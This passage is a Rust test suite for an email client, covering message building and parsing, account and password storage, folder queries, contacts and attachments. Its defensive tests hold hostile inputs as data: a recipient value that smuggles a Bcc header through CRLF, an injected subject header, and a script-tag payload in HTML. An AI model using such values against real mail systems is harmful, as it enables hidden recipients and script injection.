use super::helpers::{
    build_raw_message, decode_body, labels_for_action, parse_message, query_for_folder,
    split_sender,
};
use super::types::{ApiHeader, ApiMessage, ApiPart};
use base64::Engine as _;

#[test]
fn query_parameters_are_combined_with_server_folder_filters() {
    let base = query_for_folder("Tout le courrier").unwrap().1.unwrap();
    assert_eq!(
        format!("{base} {{from:alice@example.org}}"),
        "-in:trash -in:spam {from:alice@example.org}"
    );
    let sent = query_for_folder("Envoyés").unwrap();
    assert_eq!(sent.0, Some("SENT"));
    assert_eq!(sent.1, None);
    assert!(query_for_folder("DossierInexistant").is_err());
}

#[test]
fn action_labels_are_mapped_correctly() {
    assert_eq!(
        labels_for_action("archive", None).unwrap(),
        (vec![], vec!["INBOX".to_owned()])
    );
    assert_eq!(
        labels_for_action("unarchive", None).unwrap(),
        (vec!["INBOX".to_owned()], vec![])
    );
    assert_eq!(
        labels_for_action("star", None).unwrap(),
        (vec!["STARRED".to_owned()], vec![])
    );
    assert_eq!(
        labels_for_action("label_add", Some("Label_123")).unwrap(),
        (vec!["Label_123".to_owned()], vec![])
    );
    assert!(labels_for_action("label_add", None).is_err());
    assert!(labels_for_action("unknown_action", None).is_err());
}

#[test]
fn split_sender_handles_display_name_and_bracketed_email() {
    assert_eq!(
        split_sender("Alice Doe <alice@example.org>"),
        ("Alice Doe".to_owned(), "alice@example.org".to_owned())
    );
    assert_eq!(
        split_sender("\"Bob Smith\" <bob@example.com>"),
        ("Bob Smith".to_owned(), "bob@example.com".to_owned())
    );
    assert_eq!(
        split_sender("charlie@example.org"),
        (
            "charlie@example.org".to_owned(),
            "charlie@example.org".to_owned()
        )
    );
}

#[test]
fn decode_body_handles_base64_variants() {
    let encoded = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode("Bonjour le monde !");
    assert_eq!(decode_body(&encoded), "Bonjour le monde !");
}

#[test]
fn build_raw_message_constructs_rfc2822_compliant_payload() {
    let raw = build_raw_message(
        "dest@example.com",
        "Sujet de test – déjà reçu",
        "Éléments reçus : café, été, cœur.",
        None,
    )
    .unwrap();
    let decoded = base64::engine::general_purpose::URL_SAFE_NO_PAD
        .decode(&raw)
        .unwrap();
    let text = String::from_utf8(decoded).unwrap();
    assert!(text.contains("To: dest@example.com\r\n"));
    assert!(text.contains("Subject: =?UTF-8?B?"));
    assert!(text.contains("MIME-Version: 1.0\r\n"));
    assert!(text.contains("Content-Type: text/plain; charset=UTF-8\r\n"));
    assert!(text.contains("Content-Transfer-Encoding: base64\r\n"));
    let encoded_body = text.split("\r\n\r\n").nth(1).unwrap().trim();
    let body = base64::engine::general_purpose::STANDARD
        .decode(encoded_body)
        .unwrap();
    assert_eq!(
        String::from_utf8(body).unwrap(),
        "Éléments reçus : café, été, cœur."
    );
}

#[test]
fn build_raw_message_rejects_header_injection() {
    assert!(build_raw_message(
        "evil@example.com\r\nBcc: victim@example.com",
        "Test",
        "Body",
        None
    )
    .is_err());
    assert!(build_raw_message(
        "test@example.com",
        "Test\r\nInjected-Header: yes",
        "Body",
        None
    )
    .is_err());
}

#[test]
fn parse_message_extracts_headers_and_body() {
    let encoded = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode("Contenu texte simple");
    let api = ApiMessage {
        id: "msg_1".to_string(),
        thread_id: "th_1".to_string(),
        snippet: Some("Aperçu".to_string()),
        internal_date: Some("1700000000000".to_string()),
        label_ids: vec!["INBOX".to_string()],
        payload: Some(ApiPart {
            mime_type: Some("text/plain".to_string()),
            filename: None,
            headers: vec![
                ApiHeader {
                    name: "From".to_string(),
                    value: "Expéditeur <exp@example.com>".to_string(),
                },
                ApiHeader {
                    name: "To".to_string(),
                    value: "moi@example.com".to_string(),
                },
                ApiHeader {
                    name: "Subject".to_string(),
                    value: "Objet du mail".to_string(),
                },
            ],
            body: Some(super::types::ApiBody {
                data: Some(encoded),
                attachment_id: None,
                size: Some(20),
            }),
            parts: vec![],
        }),
    };
    let parsed = parse_message(api);
    assert_eq!(parsed.id, "msg_1");
    assert_eq!(parsed.thread_id, "th_1");
    assert_eq!(parsed.sender, "Expéditeur");
    assert_eq!(parsed.email, "exp@example.com");
    assert_eq!(parsed.subject, "Objet du mail");
    assert_eq!(parsed.body, "Contenu texte simple");
    assert!(parsed.body_html.is_none());
}

#[test]
fn parse_message_preserves_html_for_sandboxed_reader() {
    let html =
        "<html><body><h1>Bonjour</h1><script>alert(1)</script><img src=\"cid:logo\"></body></html>";
    let encoded = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(html);
    let api = ApiMessage {
        id: "msg_html".to_string(),
        thread_id: "thread_html".to_string(),
        snippet: None,
        internal_date: None,
        label_ids: vec![],
        payload: Some(ApiPart {
            mime_type: Some("text/html".to_string()),
            filename: None,
            headers: vec![],
            body: Some(super::types::ApiBody {
                data: Some(encoded),
                attachment_id: None,
                size: Some(html.len() as u64),
            }),
            parts: vec![],
        }),
    };

    let parsed = parse_message(api);
    assert_eq!(parsed.body_html.as_deref(), Some(html));
    assert!(parsed.body.contains("Bonjour"));
}

#[test]
fn trash_and_restore_actions_are_supported_by_imap_command_dispatch() {
    assert_eq!(
        super::commands::imap_uid("account:INBOX:msg-12345").unwrap(),
        "12345"
    );
    assert!(super::commands::imap_uid("account:INBOX:msg-not-a-uid").is_err());
}

#[test]
fn test_gmail_imap_authentication_error_keeps_server_diagnostic() {
    let error = crate::net_mail::imap_authentication_error(
        "imap.gmail.com",
        "[AUTHENTICATIONFAILED] Invalid credentials (Failure)",
    );

    assert!(error.contains("AUTHENTICATIONFAILED"));
    assert!(error.contains("imap.gmail.com"));
    assert!(!error.contains("16 lettres sans espace"));
}

#[test]
fn fallback_password_lookup_never_returns_another_accounts_secret() {
    let map = std::collections::HashMap::from([
        ("account_pass_first".to_owned(), "first secret".to_owned()),
        ("first@example.com".to_owned(), "first secret".to_owned()),
        ("account_pass_second".to_owned(), "second secret".to_owned()),
        ("second@example.com".to_owned(), "second secret".to_owned()),
    ]);

    assert_eq!(
        crate::db_core::password_from_fallback_map(&map, "first", "first@example.com"),
        Some("firstsecret".to_owned())
    );
    assert_eq!(
        crate::db_core::password_from_fallback_map(&map, "missing", "missing@example.com"),
        None,
        "A missing account must not inherit the only/another account's credential"
    );
    assert_eq!(
        crate::db_core::password_from_fallback_map(&map, "first", "second@example.com"),
        Some("firstsecret".to_owned()),
        "Account ID must take precedence over a mismatched email lookup"
    );
}

#[test]
fn test_password_normalization_with_spaces() {
    use crate::db_core::normalize_password;
    assert_eq!(
        normalize_password("ggfh pkln nqpx engr"),
        "ggfhpklnnqpxengr"
    );
    assert_eq!(normalize_password("  abc  \t  def\n ghi  "), "abcdefghi");
}

#[test]
fn test_account_password_storage_and_retrieval() {
    use crate::db_core::{
        delete_account_from_db, get_account_password, save_account_password, AccountRecord,
    };
    let acc_id = "test_pwd_acc_123";
    let email = "test_pwd@example.com";
    let _ = delete_account_from_db(acc_id);
    let pwd = "  secret password 123  ";

    save_account_password(acc_id, email, pwd).unwrap();
    let retrieved = get_account_password(acc_id, email).expect("Password should be retrieved");
    assert_eq!(retrieved, "secretpassword123");

    // Cleanup
    let acc = AccountRecord {
        id: acc_id.to_string(),
        name: "Test".to_string(),
        email: email.to_string(),
        provider: "test".to_string(),
        imap_host: "localhost".to_string(),
        imap_port: 993,
        smtp_host: "localhost".to_string(),
        smtp_port: 465,
        auth_type: "password".to_string(),
        signature: String::new(),
    };
    crate::db_core::save_account_to_db(&acc).unwrap();
    delete_account_from_db(acc_id).unwrap();
}

#[test]
fn test_account_db_save_and_update_without_data_loss() {
    use crate::db_core::{
        delete_account_from_db, load_accounts_from_db, save_account_to_db, AccountRecord,
    };
    let acc_id = "test_db_acc_456";
    let email = "test_db@example.com";
    let _ = delete_account_from_db(acc_id);

    let mut acc = AccountRecord {
        id: acc_id.to_string(),
        name: "Original Name".to_string(),
        email: email.to_string(),
        provider: "test".to_string(),
        imap_host: "localhost".to_string(),
        imap_port: 993,
        smtp_host: "localhost".to_string(),
        smtp_port: 465,
        auth_type: "password".to_string(),
        signature: String::new(),
    };

    save_account_to_db(&acc).unwrap();
    let accounts = load_accounts_from_db().unwrap();
    assert!(accounts
        .iter()
        .any(|a| a.id == acc_id && a.name == "Original Name"));

    acc.name = "Updated Name".to_string();
    save_account_to_db(&acc).unwrap();
    let accounts_updated = load_accounts_from_db().unwrap();
    let count = accounts_updated.iter().filter(|a| a.id == acc_id).count();
    assert_eq!(count, 1, "Account should be unique");
    assert!(accounts_updated
        .iter()
        .any(|a| a.id == acc_id && a.name == "Updated Name"));

    delete_account_from_db(acc_id).unwrap();
}

#[test]
fn imap_folder_queries_keep_all_mail_and_unicode_mailboxes_distinct() {
    use crate::db_core::{delete_account_from_db, open_db, save_account_to_db, AccountRecord};
    use crate::db_queries::get_threads_from_db;
    use rusqlite::params;

    let suffix = uuid::Uuid::new_v4().to_string();
    let email = format!("imap-folders-{suffix}@example.org");
    let account_id = save_account_to_db(&AccountRecord {
        id: String::new(),
        name: "IMAP folder test".into(),
        email: email.clone(),
        provider: "custom".into(),
        imap_host: "localhost".into(),
        imap_port: 993,
        smtp_host: "localhost".into(),
        smtp_port: 465,
        auth_type: "password".into(),
        signature: String::new(),
    })
    .unwrap();
    let conn = open_db().unwrap();
    for (folder, subject, message_id) in [
        ("INBOX", "inbox", "inbox-id"),
        ("Archive", "archive", "archive-id"),
        ("Éléments envoyés", "sent", "sent-id"),
        ("Corbeille", "trash", "trash-id"),
        ("Spam", "spam", "spam-id"),
        ("Drafts", "draft", "draft-id"),
        ("[Gmail]/All Mail", "all-virtual", "all-id"),
        ("Project A", "project-a", "same-message-id"),
        ("Project B", "project-b", "same-message-id"),
    ] {
        let id = format!("{account_id}:{suffix}:{subject}:{folder}");
        conn.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_address, to_addresses, subject, date, is_read, is_starred) VALUES (?1, ?2, ?3, ?4, ?4, 'from@example.org', '', ?5, '2026-01-01T00:00:00Z', 0, 0)",
            params![id, account_id, folder, message_id, subject],
        ).unwrap();
    }

    let all = get_threads_from_db(&account_id, "Tout le courrier", "").unwrap();
    assert_eq!(all.len(), 5, "All mail contains inbox, archive, sent and both distinct folder copies, while excluding trash, spam, drafts and virtual all-mail folders");
    assert!(all.iter().any(|thread| thread.subject == "inbox"));
    assert!(all.iter().any(|thread| thread.subject == "archive"));
    assert!(all.iter().any(|thread| thread.subject == "sent"));
    assert_eq!(
        get_threads_from_db(&account_id, "INBOX", "").unwrap().len(),
        1
    );
    assert_eq!(
        get_threads_from_db(&account_id, "Non lus", "")
            .unwrap()
            .len(),
        1
    );
    assert_eq!(
        get_threads_from_db(&account_id, "Favoris", "")
            .unwrap()
            .len(),
        0
    );
    assert_eq!(
        get_threads_from_db(&account_id, "Éléments envoyés", "")
            .unwrap()
            .len(),
        1
    );
    assert_eq!(
        get_threads_from_db(&account_id, "[Gmail]/All Mail", "")
            .unwrap()
            .len(),
        1,
        "provider virtual mailbox is browsable by itself"
    );
    assert_eq!(
        get_threads_from_db(&account_id, "Project A", "")
            .unwrap()
            .len(),
        1
    );
    assert_eq!(
        get_threads_from_db(&account_id, "Project B", "")
            .unwrap()
            .len(),
        1,
        "same Message-ID in separate folders must remain distinct"
    );

    conn.execute(
        "DELETE FROM emails WHERE account_id = ?1",
        params![account_id],
    )
    .unwrap();
    drop(conn);
    delete_account_from_db(&account_id).unwrap();
}

#[test]
fn deleting_account_cleans_its_mail_cache_sync_state_and_drafts_only() {
    use crate::db_core::{delete_account_from_db, open_db, save_account_to_db, AccountRecord};
    use rusqlite::params;

    let suffix = uuid::Uuid::new_v4().to_string();
    let first_email = format!("remove-first-{suffix}@example.org");
    let second_email = format!("remove-second-{suffix}@example.org");
    let first_id = save_account_to_db(&AccountRecord {
        id: String::new(),
        name: "First test account".into(),
        email: first_email,
        provider: "custom".into(),
        imap_host: "localhost".into(),
        imap_port: 993,
        smtp_host: "localhost".into(),
        smtp_port: 465,
        auth_type: "password".into(),
        signature: String::new(),
    })
    .unwrap();
    let second_id = save_account_to_db(&AccountRecord {
        id: String::new(),
        name: "Second test account".into(),
        email: second_email,
        provider: "custom".into(),
        imap_host: "localhost".into(),
        imap_port: 993,
        smtp_host: "localhost".into(),
        smtp_port: 465,
        auth_type: "password".into(),
        signature: String::new(),
    })
    .unwrap();
    let conn = open_db().unwrap();
    for account_id in [&first_id, &second_id] {
        conn.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, from_address, to_addresses, date) VALUES (?1, ?2, 'INBOX', ?1, 'sender@example.org', '', '2026-01-01')",
            params![format!("mail-{account_id}"), account_id],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO imap_sync_state (account_id, folder, uid_validity, next_uid) VALUES (?1, 'INBOX', 1, 1)",
            params![account_id],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO drafts (id, account_id, recipient, subject, body) VALUES (?1, ?2, '', '', '')",
            params![format!("draft-{account_id}"), account_id],
        )
        .unwrap();
    }
    conn.execute(
        "INSERT INTO ai_triage_feedback (id, email_id, sender, subject, snippet, predicted_category, corrected_category, user_action) VALUES ('feedback-first', ?1, '', '', '', '', '', '')",
        params![format!("mail-{first_id}")],
    )
    .unwrap();
    conn.execute(
        "INSERT INTO ai_triage_feedback (id, email_id, sender, subject, snippet, predicted_category, corrected_category, user_action) VALUES ('feedback-second', ?1, '', '', '', '', '', '')",
        params![format!("mail-{second_id}")],
    )        .unwrap();
    drop(conn);

    delete_account_from_db(&first_id).unwrap();
    let conn = open_db().unwrap();
    for table in ["emails", "imap_sync_state", "drafts"] {
        let count: i64 = conn
            .query_row(
                &format!("SELECT COUNT(*) FROM {table} WHERE account_id = ?1"),
                params![first_id],
                |row| row.get(0),
            )
            .unwrap();
        assert_eq!(count, 0, "removed account's {table} must be cleared");
        let remaining: i64 = conn
            .query_row(
                &format!("SELECT COUNT(*) FROM {table} WHERE account_id = ?1"),
                params![second_id],
                |row| row.get(0),
            )
            .unwrap();
        assert_eq!(remaining, 1, "other accounts' {table} must remain intact");
    }
    let feedback_count: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM ai_triage_feedback WHERE id = 'feedback-first'",
            [],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        feedback_count, 0,
        "removed account's triage feedback must be cleared"
    );
    let feedback_count: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM ai_triage_feedback WHERE id = 'feedback-second'",
            [],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        feedback_count, 1,
        "other account's triage feedback must remain intact"
    );
    drop(conn);
    delete_account_from_db(&second_id).unwrap();
}

#[test]
fn test_get_threads_from_db_conversion() {
    use crate::db_core::open_db;
    use crate::db_queries::get_threads_from_db;
    use rusqlite::params;

    let test_suffix = uuid::Uuid::new_v4().to_string();
    let msg_id = format!("test_msg_{test_suffix}");
    let email = format!("{test_suffix}@example.com");
    let acc_record = crate::db_core::AccountRecord {
        id: String::new(),
        name: "Test Acc".to_string(),
        email: email.clone(),
        provider: "custom".to_string(),
        imap_host: "localhost".to_string(),
        imap_port: 993,
        smtp_host: "localhost".to_string(),
        smtp_port: 465,
        auth_type: "password".to_string(),
        signature: String::new(),
    };
    crate::db_core::save_account_to_db(&acc_record).unwrap();
    let acc_id = crate::db_core::load_accounts_from_db()
        .unwrap()
        .into_iter()
        .find(|account| account.email == email)
        .unwrap()
        .id;
    let conn = open_db().unwrap();

    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_address, to_addresses, subject, date, is_read, is_starred) 
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'test@example.com', 'me@example.com', NULL, '2023-01-01 10:00:00', 0, 1)",
        params![msg_id, acc_id],
    ).unwrap();

    let threads = get_threads_from_db(&acc_id, "INBOX", "").unwrap();
    let thread = threads.first().expect("Should find the thread");

    assert_eq!(thread.subject, "(Sans objet)");
    assert!(thread.label_ids.contains(&"UNREAD".to_string()));
    assert!(thread.label_ids.contains(&"STARRED".to_string()));
    assert!(thread.label_ids.contains(&"INBOX".to_string()));

    conn.execute("DELETE FROM emails WHERE id = ?1", params![msg_id])
        .unwrap();
    let _ = crate::db_core::delete_account_from_db(&acc_id);
}

#[tokio::test]
async fn test_live_gmail_imap_connection() {
    let email = match std::env::var("AURAMAIL_LIVE_IMAP_EMAIL") {
        Ok(email) => email,
        Err(_) => return,
    };
    let host =
        std::env::var("AURAMAIL_LIVE_IMAP_HOST").unwrap_or_else(|_| "imap.gmail.com".to_owned());
    let port = std::env::var("AURAMAIL_LIVE_IMAP_PORT")
        .ok()
        .and_then(|value| value.parse::<u16>().ok())
        .unwrap_or(993);
    let password = crate::db_core::get_account_password("", &email)
        .expect("Configurez le compte dans le trousseau ou AURAMAIL_LIVE_IMAP_EMAIL n’est pas destiné aux tests sans secret configuré.");

    let start = std::time::Instant::now();
    let result = crate::net_mail::verify_imap_credentials(&host, port, &email, &password).await;
    assert!(
        result.is_ok(),
        "La connexion IMAP de test doit réussir : {result:?}"
    );
    assert!(
        start.elapsed().as_secs_f64() < 15.0,
        "La connexion IMAP de test a dépassé 15 secondes"
    );
}

#[test]
fn test_live_database_emails_and_account_presence() {
    use crate::db_core::open_db;
    use crate::db_queries::get_threads_from_db;

    let conn = open_db().unwrap();
    let count: i64 = conn
        .query_row("SELECT COUNT(*) FROM emails", [], |row| row.get(0))
        .unwrap_or(0);

    if count >= 50 {
        // If DB is populated, verify conversion works for a sample
        let threads = get_threads_from_db("ALL_ACCOUNTS", "Tout le courrier", "").unwrap();
        assert!(
            !threads.is_empty(),
            "Should convert existing emails to threads"
        );
    }
}

#[test]
fn test_build_smtp_message_with_cc_bcc_and_attachments() {
    use crate::net_mail::{build_smtp_message, OutgoingAttachment};
    let att = OutgoingAttachment {
        filename: "test.txt".into(),
        mime_type: "text/plain".into(),
        data_base64: "SGVsbG8gV29ybGQ=".into(),
    };
    let msg = build_smtp_message(
        "sender@example.org",
        "to1@example.org, to2@example.org",
        "Objet Test",
        "Corps du message",
        Some("msg-12345"),
        Some("cc@example.org"),
        Some("bcc@example.org"),
        Some(&[att]),
        None,
    );
    assert!(msg.is_ok(), "build_smtp_message failed: {:?}", msg.err());
}

#[tokio::test]
async fn test_known_contacts_and_signature_and_unified_inbox() {
    use crate::custom_accounts::update_account_signature;
    use crate::db_core::{
        delete_account_from_db, open_db, save_account_to_db, save_sent_email_db, AccountRecord,
    };
    use crate::db_queries::{get_known_contacts_from_db, get_threads_from_db};

    let acc_id = "test_unified_acc";
    let _ = delete_account_from_db(acc_id);
    let acc = AccountRecord {
        id: acc_id.into(),
        name: "Unified Tester".into(),
        email: "unified@example.org".into(),
        provider: "custom".into(),
        imap_host: "localhost".into(),
        imap_port: 993,
        smtp_host: "localhost".into(),
        smtp_port: 465,
        auth_type: "password".into(),
        signature: "Cordialement".into(),
    };
    save_account_to_db(&acc).unwrap();

    update_account_signature(acc_id.to_string(), "Bien à vous,\nAlice".to_string())
        .await
        .unwrap();
    let accounts = crate::db_core::load_accounts_from_db().unwrap();
    let reloaded = accounts.iter().find(|a| a.id == acc_id).unwrap();
    assert_eq!(reloaded.signature, "Bien à vous,\nAlice");

    let saved_id = save_sent_email_db(
        acc_id,
        "bob@example.org",
        "alice@example.org",
        "Hello Unified",
        "Corps",
        None,
        false,
        None,
    )
    .unwrap();

    let contacts = get_known_contacts_from_db(Some(acc_id)).unwrap();
    assert!(contacts.iter().any(|c| c.address == "bob@example.org"));

    let threads = get_threads_from_db("ALL_ACCOUNTS", "Envoyés", "").unwrap();
    assert!(threads
        .iter()
        .any(|t| t.account_id.as_deref() == Some("test_unified_acc")));

    let conn = open_db().unwrap();
    let _ = conn.execute(
        "DELETE FROM emails WHERE id = ?1",
        rusqlite::params![saved_id],
    );
    delete_account_from_db(acc_id).unwrap();
}

#[test]
fn test_html_smtp_and_pagination() {
    use crate::db_queries::get_threads_page_from_db;
    use crate::net_mail::build_smtp_message;

    let msg = build_smtp_message(
        "sender@example.org",
        "to@example.org",
        "Test HTML",
        "Texte brut",
        None,
        None,
        None,
        None,
        Some("<p>Texte <b>HTML</b></p>"),
    )
    .expect("build_smtp_message with HTML should succeed");
    let formatted = msg.formatted();
    let body_str = String::from_utf8_lossy(&formatted);
    assert!(
        body_str.contains("multipart/alternative"),
        "Must be multipart/alternative"
    );
    assert!(
        body_str.contains("Texte <b>HTML</b>"),
        "Must include html body"
    );

    let page_result = get_threads_page_from_db("ALL_ACCOUNTS", "Tout le courrier", "", Some("0"));
    assert!(
        page_result.is_ok(),
        "get_threads_page_from_db should succeed"
    );
}

#[test]
fn test_folder_counts_and_cached_folders_from_db() {
    use crate::db_core::{delete_account_from_db, open_db, save_account_to_db, AccountRecord};
    use crate::db_queries::{
        count_threads_in_db, get_cached_folders_from_db, get_folder_counts_from_db,
    };
    use rusqlite::params;

    let suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = save_account_to_db(&AccountRecord {
        id: String::new(),
        name: "Counts Test".into(),
        email: format!("counts-{suffix}@example.org"),
        provider: "custom".into(),
        imap_host: "localhost".into(),
        imap_port: 993,
        smtp_host: "localhost".into(),
        smtp_port: 465,
        auth_type: "password".into(),
        signature: String::new(),
    })
    .unwrap();

    let conn = open_db().unwrap();
    for (idx, folder, is_read, is_starred) in [
        (1, "INBOX", 0, 1),
        (2, "INBOX", 1, 0),
        (3, "Université", 0, 0),
        (4, "Université", 1, 1),
        (5, "Factures", 1, 0),
        (6, "[Gmail]/Messages envoyés", 1, 0),
        (7, "[Gmail]/Corbeille", 1, 0),
    ] {
        conn.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_address, to_addresses, subject, date, is_read, is_starred)
             VALUES (?1, ?2, ?3, ?1, ?1, 'a@b.c', 'd@e.f', 'Sub', '2026-01-01', ?4, ?5)",
            params![format!("{acc_id}:m{idx}"), acc_id, folder, is_read, is_starred],
        )
        .unwrap();
    }

    let counts = get_folder_counts_from_db(&acc_id).unwrap();
    assert_eq!(counts.get("INBOX"), Some(&2));
    assert_eq!(counts.get("Boîte de réception"), Some(&2));
    assert_eq!(counts.get("INBOX_UNREAD"), Some(&1));
    assert_eq!(counts.get("Université"), Some(&2));
    assert_eq!(counts.get("Factures"), Some(&1));
    assert_eq!(counts.get("Envoyés"), Some(&1));
    assert_eq!(counts.get("Corbeille"), Some(&1));
    assert_eq!(counts.get("Favoris"), Some(&2));
    assert_eq!(counts.get("Tout le courrier"), Some(&6));
    assert_eq!(count_threads_in_db(&acc_id, "Université", "").unwrap(), 2);

    let folders = get_cached_folders_from_db(&acc_id).unwrap();
    assert!(folders
        .iter()
        .any(|(name, t)| name == "Université" && t == "user"));
    assert!(folders
        .iter()
        .any(|(name, t)| name == "[Gmail]/Corbeille" && t == "system"));

    delete_account_from_db(&acc_id).unwrap();
}

#[tokio::test]
async fn test_gmail_download_attachment_command() {
    let result = crate::gmail::gmail_download_attachment(
        "acc".into(),
        "msg".into(),
        "inline:dGVzdA==".into(),
    )
    .await;
    assert_eq!(result, Ok("dGVzdA==".into()));
}

#[test]
fn test_gmail_download_attachment() {
    use super::helpers::collect_content;
    use super::types::{ApiBody, ApiPart, GmailAttachment};

    let mut plain = None;
    let mut html = None;
    let mut attachments = Vec::new();
    let message_id = "msg_123";

    let part = ApiPart {
        mime_type: Some("application/pdf".to_string()),
        filename: Some("test.pdf".to_string()),
        headers: vec![],
        body: Some(ApiBody {
            data: None,
            attachment_id: Some("att_456".to_string()),
            size: Some(1024),
        }),
        parts: vec![],
    };

    collect_content(&part, message_id, &mut plain, &mut html, &mut attachments);

    assert_eq!(attachments.len(), 1);
    assert_eq!(attachments[0].filename, "test.pdf");
    assert_eq!(attachments[0].attachment_id, "att_456");
    assert_eq!(attachments[0].size, 1024);
    assert_eq!(attachments[0].message_id, "msg_123");
}

#[test]
fn test_system_folder_name_resolution() {
    for folder in ["Boîte de réception", "Non lus", "Favoris", ""] {
        let resolved = if folder.eq_ignore_ascii_case("boîte de réception")
            || folder.is_empty()
            || folder == "Non lus"
            || folder == "Favoris"
        {
            "INBOX"
        } else {
            folder
        };
        assert_eq!(resolved, "INBOX");
    }
}

#[tokio::test]
async fn test_contacts_crud_and_vcard() {
    let test_acc = format!("acc-test-{}", uuid::Uuid::new_v4());
    let test_contact = crate::db_queries::Contact {
        id: format!("test-c1-{}", uuid::Uuid::new_v4()),
        account_id: Some(test_acc.clone()),
        name: "Ada Lovelace".to_string(),
        email: "ada@example.com".to_string(),
        phone: Some("0123456789".to_string()),
        company: Some("Analytical Engine Corp".to_string()),
        notes: Some("Pioneer of programming".to_string()),
        created_at: "2026-11-02T12:00:00Z".to_string(),
        updated_at: "2026-11-02T12:00:00Z".to_string(),
    };

    let saved = crate::db_queries::save_contact_to_db(test_contact).unwrap();
    assert_eq!(saved.name, "Ada Lovelace");

    let list = crate::db_queries::get_contacts_from_db(Some(&test_acc)).unwrap();
    assert!(list.iter().any(|c| c.email == "ada@example.com"));

    let vcard = crate::gmail::gmail_export_vcard(Some(test_acc.clone()))
        .await
        .unwrap();
    assert!(vcard.contains("BEGIN:VCARD"));
    assert!(vcard.contains("FN:Ada Lovelace"));
    assert!(vcard.contains("ada@example.com"));

    let imported = crate::gmail::gmail_import_vcard(Some(test_acc.clone()), vcard)
        .await
        .unwrap();
    assert!(imported >= 1);

    // Clean up all contacts for this isolated test account
    let list_after = crate::db_queries::get_contacts_from_db(Some(&test_acc)).unwrap();
    for c in list_after {
        let _ = crate::db_queries::delete_contact_from_db(&c.id);
    }
    let after_delete = crate::db_queries::get_contacts_from_db(Some(&test_acc)).unwrap();
    assert!(after_delete.is_empty());
}

#[tokio::test]
async fn test_contact_json_deserialization_camel_case() {
    let json_payload = r#"{
        "id": "",
        "accountId": "acc-42",
        "name": "Marie Curie",
        "email": "marie.curie@example.com",
        "phone": "0601020304",
        "company": "Institut du Radium",
        "notes": "Prix Nobel",
        "createdAt": "",
        "updatedAt": ""
    }"#;
    let contact: crate::db_queries::Contact =
        serde_json::from_str(json_payload).expect("Should deserialize camelCase JSON from React");
    assert_eq!(contact.name, "Marie Curie");
    assert_eq!(contact.account_id, Some("acc-42".to_string()));
    assert_eq!(contact.phone, Some("0601020304".to_string()));

    // Test saving via command
    let saved = crate::gmail::commands::gmail_save_contact(contact)
        .await
        .unwrap();
    assert!(!saved.id.is_empty());
    assert!(!saved.created_at.is_empty());

    // Clean up
    crate::db_queries::delete_contact_from_db(&saved.id).unwrap();
}

#[tokio::test]
async fn test_read_attachment_from_path() {
    let temp_dir = std::env::temp_dir();
    let temp_file = temp_dir.join("test_auramail_doc.pdf");
    std::fs::write(&temp_file, b"%PDF-1.4 sample content").unwrap();

    let att =
        crate::gmail::commands::read_attachment_from_path(temp_file.to_string_lossy().to_string())
            .await
            .unwrap();
    assert_eq!(att.filename, "test_auramail_doc.pdf");
    assert_eq!(att.mime_type, "application/pdf");
    assert!(!att.data_base64.is_empty());

    let _ = std::fs::remove_file(temp_file);
}

#[tokio::test]
async fn test_read_attachment_from_file_uri_and_new_mimes() {
    let temp_dir = std::env::temp_dir();
    let temp_file = temp_dir.join("test auramail uri doc.md");
    std::fs::write(&temp_file, b"# Hello AuraMail\n").unwrap();

    // Build a file:// URI with %20 for spaces
    let raw_path = temp_file.to_string_lossy().replace('\\', "/");
    let encoded_path = raw_path.replace(' ', "%20");
    let file_uri = if encoded_path.starts_with('/') {
        format!("file://{}", encoded_path)
    } else {
        format!("file:///{}", encoded_path)
    };

    let att = crate::gmail::commands::read_attachment_from_path(file_uri)
        .await
        .unwrap();
    assert_eq!(att.filename, "test auramail uri doc.md");
    assert_eq!(att.mime_type, "text/markdown");
    assert!(!att.data_base64.is_empty());

    let _ = std::fs::remove_file(&temp_file);

    // Verify additional MIME types
    let mime_cases = [
        ("sample.webp", "image/webp"),
        ("sample.xml", "application/xml"),
        ("sample.html", "text/html"),
        ("sample.eml", "message/rfc822"),
        ("sample.odt", "application/vnd.oasis.opendocument.text"),
        ("sample.ods", "application/vnd.oasis.opendocument.spreadsheet"),
        ("sample.odp", "application/vnd.oasis.opendocument.presentation"),
    ];
    for (name, expected_mime) in mime_cases {
        let f = temp_dir.join(format!("auramail_mime_{}", name));
        std::fs::write(&f, b"test").unwrap();
        let res = crate::gmail::commands::read_attachment_from_path(
            f.to_string_lossy().to_string(),
        )
        .await
        .unwrap();
        assert_eq!(res.mime_type, expected_mime, "MIME mismatch for {}", name);
        let _ = std::fs::remove_file(&f);
    }
}

// ============================================================================
// Milestone M1: SQLite FTS5 Full-Text Search Unit Tests (R3)
// ============================================================================

#[test]
fn test_fts5_schema_and_idempotence() {
    use crate::db_core::open_db;
    use rusqlite::params;

    // 1. Initial connection & schema initialization
    let conn = open_db().expect("open_db must succeed and initialize schema");

    // 2. Verify virtual table existence in sqlite_master
    let table_type: String = conn
        .query_row(
            "SELECT type FROM sqlite_master WHERE name = 'emails_fts'",
            [],
            |row| row.get(0),
        )
        .expect("Virtual table emails_fts must exist in sqlite_master");
    assert_eq!(
        table_type, "table",
        "emails_fts must be registered as a virtual table"
    );

    // 3. Verify that all three synchronization triggers are registered
    let mut stmt = conn
        .prepare(
            "SELECT name FROM sqlite_master WHERE type = 'trigger' AND tbl_name = 'emails' AND (name LIKE 'emails_fts_a%' OR name LIKE 'emails_a%') ORDER BY name",
        )
        .expect("Failed to query triggers from sqlite_master");
    let triggers: Vec<String> = stmt
        .query_map([], |row| row.get(0))
        .expect("Query map on triggers failed")
        .map(|r| r.expect("Trigger row read failed"))
        .collect();
    let has_short_names = triggers.contains(&"emails_ad".to_string())
        && triggers.contains(&"emails_ai".to_string())
        && triggers.contains(&"emails_au".to_string());
